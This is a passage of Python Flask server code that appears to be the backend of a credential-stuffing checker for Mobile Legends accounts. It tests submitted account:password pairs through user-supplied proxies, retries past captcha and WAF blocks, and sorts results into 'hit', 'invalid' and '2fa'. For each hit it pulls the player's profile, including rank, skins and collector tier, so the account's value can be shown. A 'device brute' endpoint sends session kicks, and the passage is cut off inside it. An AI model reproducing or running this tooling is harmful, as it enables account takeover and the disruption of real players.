        'needemailcode' in raw
        or 'error_needemailcode' in raw
        or 'email code' in raw
        or '2fa' in raw
        or code_i in (1006, 1007, 1010)
    ):
        return '2fa'
    if code_i == 0 or code == '0' or body.get('success') is True:
        return 'hit'
    # some builds only set message success
    if 'success' in raw and 'error' not in raw and code_i in (0, None):
        return 'hit'
    if code_i is not None and code_i != 0:
        return 'error'
    return 'error'


def _dig_role_zone(obj, depth=0):
    """Best-effort extract role_id + zone from nested login body."""
    if depth > 6 or obj is None:
        return None, None
    if isinstance(obj, dict):
        keys = {str(k).lower(): k for k in obj.keys()}
        role = None
        zone = None
        for rk in ('role_id', 'roleid', 'playerid', 'player_id', 'account_id', 'uid', 'guid'):
            if rk in keys:
                try:
                    role = int(obj[keys[rk]])
                except Exception:
                    role = obj[keys[rk]]
                break
        for zk in ('zone_id', 'zoneid', 'zone', 'server_id', 'serverid', 'server'):
            if zk in keys:
                try:
                    zone = int(obj[keys[zk]])
                except Exception:
                    zone = obj[keys[zk]]
                break
        if role is not None and zone is not None:
            try:
                return int(role), int(zone)
            except Exception:
                pass
        for v in obj.values():
            r, z = _dig_role_zone(v, depth + 1)
            if r is not None and z is not None:
                return r, z
    elif isinstance(obj, list):
        for v in obj[:20]:
            r, z = _dig_role_zone(v, depth + 1)
            if r is not None and z is not None:
                return r, z
    return None, None


def _simple_info_from_lookup_info(info):
    """Strip heavy fields — only what website collector UI needs."""
    if not info or not isinstance(info, dict):
        return None
    pts = info.get('collector_point')
    if pts is None:
        pts = info.get('collector_points')
    try:
        pts = int(pts) if pts is not None else None
    except Exception:
        pts = None
    tier = info.get('collector_tier') or info.get('collector')
    # normalize Galaxy extension for high points
    if pts is not None:
        if pts < 1000:
            tier = 'New Collector'
        elif pts >= 500000:
            tier = 'Galaxy Collector'
        elif not tier or str(tier).lower() in ('no tier', 'unknown', 'n/a'):
            try:
                Lookup = _load_lookup()
                if Lookup and hasattr(Lookup, 'map_collector_point'):
                    tier = Lookup.map_collector_point(pts)
            except Exception:
                pass
    nick = info.get('nickname') or info.get('name')
    level = info.get('level')
    rank = info.get('current_rank') or info.get('rank') or info.get('high_rank')
    skins = info.get('skin_count')
    heroes = info.get('hero_count')
    return {
        'nickname': nick if nick is not None else '—',
        'level': level if level is not None else '—',
        'rank': rank if rank is not None else '—',
        'current_rank': rank if rank is not None else '—',
        'skin_count': skins if skins is not None else '—',
        'hero_count': heroes if heroes is not None else '—',
        'collector_point': pts,
        'collector_tier': tier or 'New Collector',
    }






def _dig_login_name(obj, depth=0):
    """Nickname from mtacc login JSON (data.name / name)."""
    if depth > 6 or obj is None:
        return None
    if isinstance(obj, str) and obj.strip().startswith('{'):
        try:
            import json as _j
            return _dig_login_name(_j.loads(obj), depth + 1)
        except Exception:
            return None
    if isinstance(obj, dict):
        for k in ('name', 'nickname', 'nick', 'role_name', 'rolename'):
            for key in obj.keys():
                if str(key).lower() == k:
                    v = obj[key]
                    if v and str(v).strip() and str(v).strip().lower() not in ('null', 'none'):
                        return str(v).strip()
        for prefer in ('data', 'result', 'body', 'user', 'account'):
            if prefer in obj or prefer.title() in obj:
                v = obj.get(prefer) or obj.get(prefer.title())
                n = _dig_login_name(v, depth + 1)
                if n:
                    return n
        for v in obj.values():
            if isinstance(v, (dict, list, str)):
                n = _dig_login_name(v, depth + 1)
                if n:
                    return n
    elif isinstance(obj, list):
        for v in obj[:20]:
            n = _dig_login_name(v, depth + 1)
            if n:
                return n
    return None


def _dig_guid_session(obj, depth=0):
    """Extract guid + best session/token from ML login JSON."""
    if depth > 8 or obj is None:
        return None, None
    if isinstance(obj, str):
        s = obj.strip()
        if s.startswith('{'):
            try:
                import json as _j
                return _dig_guid_session(_j.loads(s), depth + 1)
            except Exception:
                return None, None
        return None, None
    if isinstance(obj, dict):
        keys = {str(k).lower(): k for k in obj.keys()}
        guid = None
        sess_candidates = []
        for gk in (
            'guid', 'uid', 'account_id', 'accountid', 'user_id', 'userid',
            'openid', 'ml_guid',
        ):
            if gk in keys:
                raw = obj[keys[gk]]
                try:
                    guid = int(str(raw).strip())
                except Exception:
                    guid = None
                if guid:
                    break
        for sk in (
            'session', 'token', 'u_atoken', 'atoken', 'access_token',
            'session_key', 'sessionkey', 'stoken', 'skey', 'authtoken',
            'auth_token', 'login_token',
        ):
            if sk in keys:
                val = obj[keys[sk]]
                if val is None:
                    continue
                val = str(val).strip()
                if val.lower() in ('0', 'null', 'none', ''):
                    continue
                if len(val) >= 12:
                    sess_candidates.append(val)
        # nested data first
        for prefer in ('data', 'result', 'body', 'params', 'user', 'account'):
            if prefer in keys:
                g, s = _dig_guid_session(obj[keys[prefer]], depth + 1)
                if g and s:
                    return g, s
        if guid and sess_candidates:
            # longest token usually the real session
            sess_candidates.sort(key=len, reverse=True)
            return guid, sess_candidates[0]
        for v in obj.values():
            g, s = _dig_guid_session(v, depth + 1)
            if g and s:
                return g, s
        if guid and sess_candidates:
            sess_candidates.sort(key=len, reverse=True)
            return guid, sess_candidates[0]
    elif isinstance(obj, list):
        for v in obj[:40]:
            g, s = _dig_guid_session(v, depth + 1)
            if g and s:
                return g, s
    return None, None


def _dig_role_zone_deep(obj, depth=0):
    """role_id + zone from login body (ML often nests under data)."""
    if depth > 8 or obj is None:
        return None, None
    if isinstance(obj, str) and obj.strip().startswith('{'):
        try:
            import json as _j
            return _dig_role_zone_deep(_j.loads(obj), depth + 1)
        except Exception:
            return None, None
    if isinstance(obj, dict):
        keys = {str(k).lower(): k for k in obj.keys()}
        role = zone = None
        for rk in ('role_id', 'roleid', 'role', 'playerid', 'player_id', 'rid'):
            if rk in keys:
                try:
                    role = int(str(obj[keys[rk]]).strip())
                except Exception:
                    pass
                if role:
                    break
        for zk in ('zone_id', 'zoneid', 'zone', 'server_id', 'serverid', 'server', 'sid'):
            if zk in keys:
                try:
                    zone = int(str(obj[keys[zk]]).strip())
                except Exception:
                    pass
                if zone is not None:
                    break
        if role and zone is not None:
            return role, zone
        for prefer in ('data', 'result', 'body', 'params', 'role', 'user'):
            if prefer in keys:
                r, z = _dig_role_zone_deep(obj[keys[prefer]], depth + 1)
                if r is not None and z is not None:
                    return r, z
        for v in obj.values():
            r, z = _dig_role_zone_deep(v, depth + 1)
            if r is not None and z is not None:
                return r, z
    elif isinstance(obj, list):
        for v in obj[:40]:
            r, z = _dig_role_zone_deep(v, depth + 1)
            if r is not None and z is not None:
                return r, z
    return None, None


def _fetch_hit_profile_via_info(body, hard_timeout=32.0):
    """user:pass HIT → info.py get_player_info(guid, session).

    Heavy path (device login + game server). Timeout raised so real success
    is not cut at 10s. Falls through to role/zone simple profile if this fails.
    """
    Info = _load_info()
    if Info is None or not hasattr(Info, 'get_player_info'):
        print("  [info] info.py / get_player_info missing", flush=True)
        return None
    guid, session = _dig_guid_session(body)
    if not guid or not session:
        # debug once: top-level keys so we can see shape of login body
        try:
            if isinstance(body, dict):
                print(f"  [info] body keys={list(body.keys())[:20]}", flush=True)
                data = body.get('data') if isinstance(body.get('data'), dict) else None
                if data:
                    print(f"  [info] data keys={list(data.keys())[:20]}", flush=True)
        except Exception:
            pass
        return None
    print(
        f"  [info] get_player_info guid={guid} sess={str(session)[:12]}… "
        f"(timeout={hard_timeout}s)",
        flush=True,
    )
    result_box = {'info': None, 'err': None}

    def _worker():
        try:
            dm = Info.DeviceManager() if hasattr(Info, 'DeviceManager') else None
            if dm is None:
                result_box['err'] = 'no_DeviceManager'
                return
            if not getattr(dm, 'devices', None):
                result_box['err'] = 'empty_devices_txt'
                print("  [info] devices.txt empty — put device ids beside hostserver", flush=True)
                return
            # fewer retries, faster fail — was 8 and often timed out
            data = Info.get_player_info(
                int(guid), str(session), dm, max_device_retries=4
            )
            flat = _flatten_info_module_result(data)
            if flat:
                result_box['info'] = flat
                print(
                    f"  [info] HIT OK {flat.get('nickname')} lv{flat.get('level')} "
                    f"{flat.get('collector_tier')}",
                    flush=True,
                )
            else:
                result_box['err'] = 'no_data'
                print("  [info] get_player_info returned empty", flush=True)
                try:
                    import json as _jj
                    print("  [info] body_snip=" + _jj.dumps(body if isinstance(body, dict) else str(body)[:400])[:400], flush=True)
                except Exception:
                    pass
        except Exception as e:
            result_box['err'] = str(e)[:120]
            print(f"  [info] get_player_info err: {e}", flush=True)

    th = threading.Thread(target=_worker, daemon=True, name='info-hit')
    th.start()
    th.join(timeout=float(hard_timeout))
    if th.is_alive():
        print(
            f"  [info] get_player_info TIMEOUT ({hard_timeout}s) — "
            f"try role/zone fallback",
            flush=True,
        )
        return None
    if result_box.get('err') and not result_box.get('info'):
        print(f"  [info] fail reason={result_box['err']}", flush=True)
    return result_box.get('info')


def _fetch_simple_profile(role_id, zone_id, max_tries=1, hard_timeout=8.0):
    """Profile on user:pass HIT via info.py only (NOT Lookup — Lookup is id/zone)."""
    Info = _load_info()
    mod = Info
    if mod is None:
        print("  [info] info.py missing beside hostserver (HIT profile needs info.py)", flush=True)
        return None
    try:
        role_i = int(role_id)
        zone_i = int(zone_id)
    except Exception:
        return None

    result_box = {'info': None}

    def _worker():
        try:
            candidates = []
            models = list(getattr(mod, 'DEVICE_MODELS', []) or [])
            dm = None
            if Info is not None and hasattr(Info, 'DeviceManager'):
                try:
                    dm = Info.DeviceManager()
                    candidates = list(dm.devices or [])
                except Exception as e:
                    print(f"  [info] DeviceManager: {e}", flush=True)
            if not candidates:
                try:
                    if hasattr(mod, 'load_device_ids'):
                        candidates = list(mod.load_device_ids() or [])
                except Exception:
                    pass
            if not candidates:
                candidates = list(getattr(mod, 'DEVICE_IDS', []) or [])
            candidates = [c for c in candidates if c and str(c).startswith(('and_', 'ios_'))]
            if not candidates:
                print("  [info] no device ids (put devices.txt beside hostserver)", flush=True)
                return
            import random as _rnd
            GC = getattr(mod, 'GameConnection', None)
            if GC is None:
                return
            for attempt in range(max(1, int(max_tries))):
                conn = None
                try:
                    device_id = None
                    if dm is not None:
                        try:
                            device_id = dm.get_next_device()
                        except Exception:
                            device_id = None
                    if not device_id:
                        device_id = _rnd.choice(candidates)
                    model = _rnd.choice(models) if models else None
                    conn = GC(device_id=device_id, device_model=model)
                    try:
                        if hasattr(conn, 'connect'):
                            conn.connect()
                    except Exception:
                        pass
                    if not conn.login_to_login_server():
                        if dm is not None:
                            try:
                                dm.mark_device_failure(device_id)
                            except Exception:
                                pass
                        continue
                    if not conn.get_game_server():
                        continue
                    if not conn.connect_to_game_server():
                        continue
                    role_detail = None
                    role_info = None
                    try:
                        if hasattr(conn, 'get_role_detail'):
                            role_detail = conn.get_role_detail(role_i, zone_i)
                        elif hasattr(conn, 'lookup_player'):
                            role_detail = conn.lookup_player(str(role_i), search_type='id', server_filter=zone_i)
                    except Exception as e:
                        print(f"  [info] role_detail {e}", flush=True)
                    try:
                        if hasattr(conn, 'get_role_info'):
                            role_info = conn.get_role_info(role_i, zone_i)
                    except Exception as e:
                        print(f"  [info] role_info {e}", flush=True)
                    info = None
                    if role_detail is not None and hasattr(mod, 'extract_player_data'):
                        try:
                            raw = role_detail
                            # wrap plain dict player as result[0][0] shape
                            if isinstance(role_detail, dict) and 0 not in role_detail:
                                raw = {0: [role_detail]}
                            creation = getattr(conn, 'creation_ts', 0) or 0
                            try:
                                extracted = mod.extract_player_data(raw, role_info, creation)
                            except TypeError:
                                extracted = mod.extract_player_data(raw, role_info)
                            info = _flatten_info_module_result(extracted) if Info else None
                            if not info:
                                info = _simple_info_from_lookup_info(extracted) if extracted else None
                            if not info and isinstance(extracted, dict):
                                info = _flatten_info_module_result(extracted)
                        except Exception as e:
                            print(f"  [info] extract {e}", flush=True)
                    if not info and role_info is not None and hasattr(mod, 'extract_player_data'):
                        try:
                            extracted = mod.extract_player_data(
                                {0: [{0: role_i, 1: zone_i, 2: ''}]}, role_info
                            )
                            info = _flatten_info_module_result(extracted) if Info else _simple_info_from_lookup_info(extracted)
                        except Exception:
                            pass
                    try:
                        conn.cleanup()
                    except Exception:
                        pass
                    if info:
                        if not info.get('collector_tier') and info.get('collector_point') is not None:
                            try:
                                if hasattr(mod, 'map_collector_point'):
                                    info['collector_tier'] = mod.map_collector_point(int(info['collector_point']))
                            except Exception:
                                pass
                        result_box['info'] = info
                        print(
                            f"  [info] OK role={role_i}/{zone_i} "
                            f"{info.get('nickname')} lv{info.get('level')} "
                            f"{info.get('collector_tier')}",
                            flush=True,
                        )
                        return
                except Exception as e:
                    print(f"  [info] try{attempt+1} {e}", flush=True)
                    try:
                        if conn:
                            conn.cleanup()
                    except Exception:
                        pass
        except Exception as e:
            print(f"  [info] worker {e}", flush=True)

    th = threading.Thread(target=_worker, daemon=True, name='info-fetch')
    th.start()
    th.join(timeout=float(hard_timeout))
    if th.is_alive():
        print(f"  [info] TIMEOUT after {hard_timeout}s — HIT without profile", flush=True)
        return None
    return result_box.get('info')


def _login_classify_body(body):
    """Return hit | invalid | 2fa | error from ML login JSON body. Lenient on success."""
    if not isinstance(body, dict):
        return 'error'
    raw = (json.dumps(body, ensure_ascii=False) + ' ' + str(body.get('message') or '') + ' ' + str(body.get('msg') or '')).lower()
    code = body.get('code')
    try:
        code_i = int(code) if code is not None and str(code).strip() != '' else None
    except Exception:
        code_i = None
    # invalid first
    if (
        code_i == 1005
        or 'passwderror' in raw
        or 'error_passwderror' in raw
        or 'wrong password' in raw
        or 'password error' in raw
    ):
        return 'invalid'
    if (
        'needemailcode' in raw
        or 'error_needemailcode' in raw
        or 'email code' in raw
        or code_i in (1006, 1007, 1010)
    ):
        return '2fa'
    # success / hit — be liberal (code 0, success true, empty error)
    if code_i == 0 or code == '0' or body.get('success') is True:
        return 'hit'
    if body.get('ok') is True and code_i is None:
        return 'hit'
    # nested data with token often means login worked
    data = body.get('data')
    if isinstance(data, dict) and (
        data.get('token') or data.get('guid') or data.get('u_atoken')
        or data.get('roleId') or data.get('role_id')
    ) and (code_i is None or code_i == 0):
        return 'hit'
    if 'success' in raw and 'error_' not in raw and (code_i is None or code_i == 0):
        return 'hit'
    if code_i is not None and code_i != 0:
        return 'error'
    return 'error'


def _enrich_login_payload(payload, status_code=None, attempts_used=None):
    """
    Turn raw login body into website-friendly result.
    HIT is always HIT even if profile fetch fails/times out.
    """
    body = {}
    base = {}
    if isinstance(payload, dict) and ('body' in payload or 'ok' in payload):
        base = dict(payload)
        body = _parse_json_maybe(payload.get('body', payload))
    else:
        body = _parse_json_maybe(payload)
        base = {}

    # if outer said ok:false with no parseable body, keep error
    status = _login_classify_body(body) if body else 'error'
    if not body and isinstance(payload, dict) and payload.get('ok') is False:
        status = 'error'

    out = {
        'ok': True if status in ('hit', 'invalid', '2fa') else bool(base.get('ok', False)),
        'status': status,
        'hit': status == 'hit',
        'body': body if body else (payload if isinstance(payload, (dict, str)) else str(payload)[:2000]),
        'status_code': status_code if status_code is not None else base.get('status_code'),
    }
    if attempts_used is not None:
        out['attempts_used'] = attempts_used

    if status == 'invalid':
        out['error'] = 'invalid'
        out['reason'] = str(body.get('message') or 'Error_PasswdError')
        try:
            record_login_verdict('invalid')
        except Exception:
            pass
        return out
    if status == '2fa':
        out['error'] = '2fa'
        out['reason'] = str(body.get('message') or 'Error_NeedEmailCode_login')
        try:
            record_login_verdict('error')
        except Exception:
            pass
        return out
    if status != 'hit':
        out['ok'] = False
        out['error'] = base.get('error') or 'login_error'
        out['reason'] = str(body.get('message') or base.get('detail') or status)
        out['retryable'] = True
        try:
            record_login_verdict('error')
        except Exception:
            pass
        return out

    # HIT — profile is optional, never flips status
    try:
        record_login_verdict('valid')
    except Exception:
        pass
    # user:pass HIT profile via info.py (NOT Lookup.py)
    info = None
    try:
        info = _fetch_hit_profile_via_info(body, hard_timeout=32.0)
    except Exception as e:
        print(f"  [info] hit profile err: {e}", flush=True)
        info = None
    if not info:
        role_id, zone_id = _dig_role_zone_deep(body)
        if role_id is None or zone_id is None:
            role_id, zone_id = _dig_role_zone(body)
        if role_id is not None and zone_id is not None:
            print(f"  [info] role/zone fallback role={role_id} zone={zone_id} (info.py)", flush=True)
            try:
                info = _fetch_simple_profile(role_id, zone_id, max_tries=2, hard_timeout=20.0)
            except Exception as e:
                print(f"  [info] skip profile: {e}", flush=True)
                info = None
        else:
            print("  [info] hit — full profile fail (no role/zone fallback in body)", flush=True)

    # Always attach display name from mtacc body (even if full profile fails)
    login_name = None
    try:
        login_name = _dig_login_name(body)
    except Exception:
        login_name = None

    if info:
        # top-level + nested so website normalize/extract never drops fields
        out.update(info)
        out['player'] = dict(info)
        out['info'] = dict(info)
        out['nickname'] = info.get('nickname') or login_name or out.get('nickname')
        out['level'] = info.get('level') if info.get('level') is not None else out.get('level')
        out['current_rank'] = info.get('current_rank') or info.get('rank') or out.get('current_rank')
        out['rank'] = out.get('current_rank')
        out['skin_count'] = info.get('skin_count') if info.get('skin_count') is not None else out.get('skin_count')
        out['hero_count'] = info.get('hero_count') if info.get('hero_count') is not None else out.get('hero_count')
        out['collector_point'] = info.get('collector_point') if info.get('collector_point') is not None else out.get('collector_point')
        out['collector_tier'] = info.get('collector_tier') or out.get('collector_tier')
        out['reason'] = 'Valid account (hit) + info'
        print(
            f"  [info] response fields nick={out.get('nickname')} lv={out.get('level')} "
            f"tier={out.get('collector_tier')} pts={out.get('collector_point')}",
            flush=True,
        )
    else:
        out['reason'] = 'Valid account (hit)'
        if login_name:
            out['nickname'] = login_name
            out['name'] = login_name
            out['player'] = {'nickname': login_name}
            out['info'] = {'nickname': login_name}
            print(f"  [info] profile empty — still sent nickname={login_name} from login body", flush=True)
        else:
            print("  [info] profile empty and no name in login body", flush=True)
    out['ok'] = True
    out['status'] = 'hit'
    out['hit'] = True
    return out


@app.route('/api/login', methods=['POST'])
@app.route('/login', methods=['POST'])
def api_login():
    d = request.get_json(force=True, silent=True) or {}
    if not d or not d.get('account') or not d.get('password'):
        return jsonify({'ok': False, 'error': 'missing_params', 'detail': 'account and password required'}), 400

    account = d['account']
    password = d['password']
    proxy_raw = (d.get('proxy') or d.get('user_proxy') or '').strip() if isinstance(d.get('proxy') or d.get('user_proxy') or '', str) else ''
    if not proxy_raw and d.get('proxy'):
        proxy_raw = str(d.get('proxy')).strip()
    proxy_curl, proxy_pw, proxy_url = _normalize_user_proxy(proxy_raw)
    if proxy_raw and not proxy_curl:
        print(f"  [api/login] bad proxy format: {proxy_raw[:60]}", flush=True)
    if proxy_curl:
        print(f"  post api/login (with proxy) {account[:24]}", flush=True)
    else:
        print(f"  post api/login (without_proxy/direct run) {account[:24]}", flush=True)

    # Transient captcha / network: more tries, but each path must fail soft.
    MAX_ATTEMPTS = 5
    last_reason = 'unknown'
    last_attempt = 0
    for attempt in range(1, MAX_ATTEMPTS + 1):
        last_attempt = attempt
        print(f"  \033[96m* LOGIN ATTEMPT {attempt}/{MAX_ATTEMPTS} [{account[:20]}]\033[0m", flush=True)
        try:
            _note_login_attempt()
        except Exception:
            pass
        kill_snap = _current_kill_gen()
        kind, payload, status_code = _try_login_once(account, password, kill_snap, proxy_pw=proxy_pw, proxy_curl=proxy_curl)
        if kind == 'json':
            _record_alive()
            enriched = _enrich_login_payload(payload, status_code=status_code, attempts_used=attempt)
            return jsonify(enriched), 200
        if kind == 'done':
            _record_alive()
            enriched = _enrich_login_payload(payload, attempts_used=attempt)
            # if pending path returned structured error, still 200 so website can classify
            return jsonify(enriched), 200
        last_reason = payload
        print(f"  \033[93m* attempt {attempt} failed: {payload}\033[0m", flush=True)
        if payload == 'killed_by_user':
            return jsonify({
                'ok': False, 'error': 'killed_by_user',
                'status': 'retryable',
                'detail': 'user pressed kill/reset',
                'retryable': True,
            }), 200
        if attempt < MAX_ATTEMPTS:
            _wait = 1.0 * attempt
            _t0 = time.time()
            while time.time() - _t0 < _wait:
                if _current_kill_gen() != kill_snap:
                    break
                time.sleep(0.1)

    # IMPORTANT: 200 not 502 — Vercel/website treat 502 as hard upstream death.
    # Proxy can be fine; captcha/WAF just didn't clear in time.
    return jsonify({
        'ok': False,
        'error': 'all_attempts_failed',
        'status': 'all_attempts_failed',
        'hit': False,
        'detail': last_reason,
        'reason': f'Ubos retries ({last_attempt}) — huling reason: {last_reason}. Proxy OK pa rin; captcha/WAF timeout, subukan ulit.',
        'attempts_used': last_attempt,
        'retryable': True,
    }), 200

@app.route('/api/kill', methods=['POST'])
def api_kill():
    global _prefetch_started, total_fail

    new_gen = _bump_kill_gen()
    old_cycle = _reset_cycle()

    with pending_logins_lock:
        killed_pending = len(pending_logins)
        pending_logins.clear()  # dict clear

    with waf_sessions_lock:
        killed_sessions = len(waf_sessions)
        waf_sessions.clear()

    drained = 0
    while not _PREFETCH_QUEUE.empty():
        try:
            _PREFETCH_QUEUE.get_nowait()
            drained += 1
        except Exception:
            break
    with _prefetch_lock:
        _prefetch_started = False

    total_fail += killed_pending
    _log(f"KILL gen={new_gen} cycle_reset={old_cycle}: sessions={killed_sessions} pending={killed_pending} drained={drained}")
    print(f"  \033[93m* KILL gen={new_gen} cycle_reset={old_cycle} * sessions={killed_sessions} pending={killed_pending} drained={drained}\033[0m", flush=True)

    return jsonify({
        'killed': killed_sessions, 'pending': killed_pending,
        'drained': drained, 'gen': new_gen, 'cycle_reset_from': old_cycle,
    })



# ══════════════════════════════════════════════════════════════════════════
#  LOOKUP (id + zone) + DEVICE BRUTE — used by website /api/check
# ══════════════════════════════════════════════════════════════════════════
def _load_lookup():
    try:
        import importlib
        return importlib.import_module('Lookup')
    except Exception as e:
        print(f"  [lookup] Lookup.py load fail: {e}", flush=True)
        return None

def _load_info():
    """Preferred profile module — info.py beside hostserver (client 2.2.38.1258.3)."""
    try:
        import importlib
        return importlib.import_module('info')
    except Exception as e:
        print(f"  [info] info.py load fail: {e}", flush=True)
        return None

def _flatten_info_module_result(player_data):
    """Normalize info.py nested extract into simple flat dict for website."""
    if not player_data or not isinstance(player_data, dict):
        return None
    if isinstance(player_data.get('player_data'), dict):
        pd = player_data['player_data']
        out = {
            'nickname': pd.get('nickname'),
            'level': pd.get('level'),
            'skin_count': pd.get('skin') or pd.get('skin_count'),
            'hero_count': pd.get('hero_count'),
            'current_rank': pd.get('current_rank') or pd.get('rank'),
            'high_rank': pd.get('high_rank'),
            'collector_point': pd.get('collector_point'),
            'collector_tier': pd.get('collector_tier'),
            'squad': pd.get('squad'),
            'last_login': pd.get('last_login'),
            'server': pd.get('server'),
        }
        if out.get('nickname') is not None or out.get('level') is not None:
            return out
    data = player_data.get('data') if isinstance(player_data.get('data'), dict) else None
    if data:
        basic = data.get('basic_info') or {}
        game = data.get('game_info') or {}
        col = data.get('collector_info') or {}
        loc = data.get('location_info') or {}
        skin_info = data.get('skin_info') or {}
        sb = skin_info.get('skin_breakdown') or {}
        out = {
            'nickname': basic.get('nickname'),
            'level': basic.get('level'),
            'role_id': basic.get('player_id'),
            'zone_id': basic.get('server'),
            'skin_count': basic.get('skin_count') or sb.get('Total Skins'),
            'hero_count': basic.get('hero_count'),
            'current_rank': game.get('current_rank'),
            'high_rank': game.get('high_rank'),
            'collector_point': col.get('collector_point'),
            'collector_tier': col.get('collector_tier'),
            'squad': game.get('squad'),
            'last_login': loc.get('last_login'),
            'server': basic.get('server'),
        }
        if out.get('nickname') is not None or out.get('level') is not None:
            return out
    if player_data.get('nickname') is not None or player_data.get('level') is not None:
        return {
            'nickname': player_data.get('nickname'),
            'level': player_data.get('level'),
            'skin_count': player_data.get('skin_count') or player_data.get('skin'),
            'hero_count': player_data.get('hero_count'),
            'current_rank': player_data.get('current_rank') or player_data.get('rank'),
            'collector_point': player_data.get('collector_point'),
            'collector_tier': player_data.get('collector_tier'),
        }
    return None

def _load_v2():
    try:
        import importlib
        return importlib.import_module('V2')
    except Exception as e:
        print(f"  [brute] V2.py load fail: {e}", flush=True)
        return None


@app.route('/api/lookup', methods=['POST'])
def api_lookup():
    """Lookup by player id + zone — Lookup.py ONLY (info.py is for user:pass HIT profile)."""
    d = request.get_json(force=True, silent=True) or {}
    player_id = str(d.get('player_id') or d.get('id') or d.get('role_id') or '').strip()
    zone = str(d.get('zone') or d.get('zone_id') or d.get('server') or '').strip()
    print(f"  [api/lookup] id={player_id} zone={zone} (Lookup.py)", flush=True)
    if not player_id or not zone:
        return jsonify({'ok': False, 'error': 'need_id_zone', 'reason': 'player_id + zone required'}), 400
    try:
        zone_i = int(zone)
        role_i = int(player_id)
    except Exception:
        return jsonify({'ok': False, 'error': 'bad_id_zone', 'reason': 'id/zone must be numeric'}), 400

    Lookup = _load_lookup()
    if Lookup is None:
        return jsonify({
            'ok': False, 'error': 'no_lookup',
            'reason': 'Lookup.py / sdp.py missing beside hostserver.py',
        }), 500

    models = list(getattr(Lookup, 'DEVICE_MODELS', []) or [])
    candidates = []
    try:
        if hasattr(Lookup, 'load_device_ids'):
            candidates = list(Lookup.load_device_ids() or [])
    except Exception as e:
        print(f"  [api/lookup] load_device_ids: {e}", flush=True)
    if not candidates:
        candidates = list(getattr(Lookup, 'DEVICE_IDS', []) or [])
    random.shuffle(candidates)
    candidates = [c for c in candidates if c and str(c).startswith(('and_', 'ios_'))][:24]
    if not candidates:
        return jsonify({
            'ok': False, 'error': 'no_device',
            'reason': 'Walang device id list sa Lookup.py / devices beside host.',
        }), 500

    last_err = 'login_failed'
    for attempt, device_id in enumerate(candidates):
        model = random.choice(models) if models else None
        conn = None
        try:
            conn = Lookup.GameConnection(device_id=device_id, device_model=model)
            try:
                conn.connect()
            except Exception as e:
                last_err = f'connect_login_srv:{e}'
                continue
            if not conn.login_to_login_server():
                last_err = 'LOGIN_FAILED'
                print(f"  [api/lookup] try{attempt} LOGIN_FAILED device={str(device_id)[:28]}", flush=True)
                try: conn.cleanup()
                except Exception: pass
                continue
            if not conn.get_game_server():
                last_err = 'SERVER_SELECTION_FAILED'
                try: conn.cleanup()
                except Exception: pass
                continue
            if not conn.connect_to_game_server():
                last_err = 'GS_CONNECT_FAILED'
                try: conn.cleanup()
                except Exception: pass
                continue

            info = None
            # lookup_player by id
            try:
                if hasattr(conn, 'lookup_player'):
                    result = conn.lookup_player(str(role_i), search_type='id', server_filter=zone_i)
                    if result and hasattr(Lookup, 'extract_player_data'):
                        try:
                            info = Lookup.extract_player_data(result)
                        except Exception as e:
                            print(f"  [api/lookup] extract {e}", flush=True)
            except Exception as e:
                print(f"  [api/lookup] lookup_player {e}", flush=True)

            if not info:
                try:
                    if hasattr(conn, 'get_role_info'):
                        role = conn.get_role_info(role_i, zone_i)
                        if role is not None and hasattr(Lookup, 'extract_player_data'):
                            info = Lookup.extract_player_data(
                                {0: [{0: role_i, 1: zone_i, 2: ''}]}, role
                            )
                except Exception as e:
                    print(f"  [api/lookup] get_role_info {e}", flush=True)

            try:
                conn.cleanup()
            except Exception:
                pass

            if info:
                simple = _simple_info_from_lookup_info(info) if isinstance(info, dict) else None
                if not simple and isinstance(info, dict):
                    simple = {
                        'nickname': info.get('nickname'),
                        'level': info.get('level'),
                        'skin_count': info.get('skin_count') or info.get('skin'),
                        'hero_count': info.get('hero_count'),
                        'current_rank': info.get('current_rank') or info.get('rank'),
                        'collector_point': info.get('collector_point'),
                        'collector_tier': info.get('collector_tier'),
                    }
                if simple:
                    if not simple.get('collector_tier') and simple.get('collector_point') is not None:
                        try:
                            if hasattr(Lookup, 'map_collector_point'):
                                simple['collector_tier'] = Lookup.map_collector_point(int(simple['collector_point']))
                        except Exception:
                            pass
                    print(f"  [api/lookup] OK {player_id}/{zone} via Lookup.py", flush=True)
                    return jsonify({
                        'ok': True, 'status': 'ok',
                        'player_id': player_id, 'zone': zone,
                        'info': simple,
                        'nickname': simple.get('nickname'),
                        'level': simple.get('level'),
                        'rank': simple.get('current_rank'),
                        'skin_count': simple.get('skin_count'),
                        'hero_count': simple.get('hero_count'),
                        'collector_point': simple.get('collector_point'),
                        'collector_tier': simple.get('collector_tier'),
                        'reason': 'Lookup OK.',
                        'source': 'Lookup.py',
                    })
            last_err = 'not_found'
            print(f"  [api/lookup] try{attempt} no info, next device…", flush=True)
        except Exception as e:
            last_err = str(e)[:160]
            print(f"  [api/lookup] try{attempt} exception {e}", flush=True)
            try:
                if conn:
                    conn.cleanup()
            except Exception:
                pass

    reason = last_err
    if last_err == 'LOGIN_FAILED':
        reason = 'LOGIN_FAILED — Lookup device list / network.'
    elif last_err == 'not_found':
        reason = f'Walang player data para sa {player_id}/{zone}'
    return jsonify({
        'ok': False, 'error': last_err if last_err != 'not_found' else 'not_found',
        'reason': reason, 'player_id': player_id, 'zone': zone,
        'source': 'Lookup.py',
    }), 200



@app.route('/api/brute', methods=['POST'])
@app.route('/api/device', methods=['POST'])
def api_brute():
    """Device-id validate / kick brute via V2.py — never email:pass login."""
    d = request.get_json(force=True, silent=True) or {}
    target = str(
        d.get('target') or d.get('device_id') or d.get('device') or d.get('dev') or d.get('account') or ''
    ).strip()
    validate_only = d.get('validate_only') in (True, 1, '1', 'true', 'True') or str(d.get('mode', '')).lower() in ('validate', 'check', 'info')
    try:
        kicks = int(d.get('kicks') or d.get('loops') or d.get('count') or (0 if validate_only else 1))
    except Exception:
        kicks = 1
    kicks = max(0, min(kicks, 200))
    do_kick = (not validate_only) and kicks > 0
    print(f"  [api/brute] target={target[:40]} validate={validate_only} kicks={kicks}", flush=True)
    if not target:
        return jsonify({'ok': False, 'error': 'need_target', 'status': 'error'}), 400

    v2 = _load_v2()
    if v2 is None:
        return jsonify({'ok': False, 'error': 'no_v2', 'reason': 'V2.py missing beside hostserver.py', 'status': 'error'}), 500

    fetch_fn = getattr(v2, 'fetch_session_profile', None)
    kick_fn = getattr(v2, 'send_session_kick', None)
    if not fetch_fn:
        return jsonify({'ok': False, 'error': 'no_fetch', 'status': 'error'}), 500

    try:
        profile = fetch_fn(target)
    except Exception as e:
